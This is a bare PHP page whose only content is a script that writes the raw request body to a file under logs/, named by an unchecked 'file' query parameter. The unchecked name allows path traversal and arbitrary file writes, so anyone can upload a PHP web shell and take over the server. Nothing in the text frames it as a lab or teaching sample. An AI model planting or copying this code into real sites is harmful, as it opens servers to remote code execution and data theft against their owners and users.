<html>
<body>
<?php
file_put_contents ('logs/' . $_GET['file'], file_get_contents('php://input'));
?>
</body>
</html>
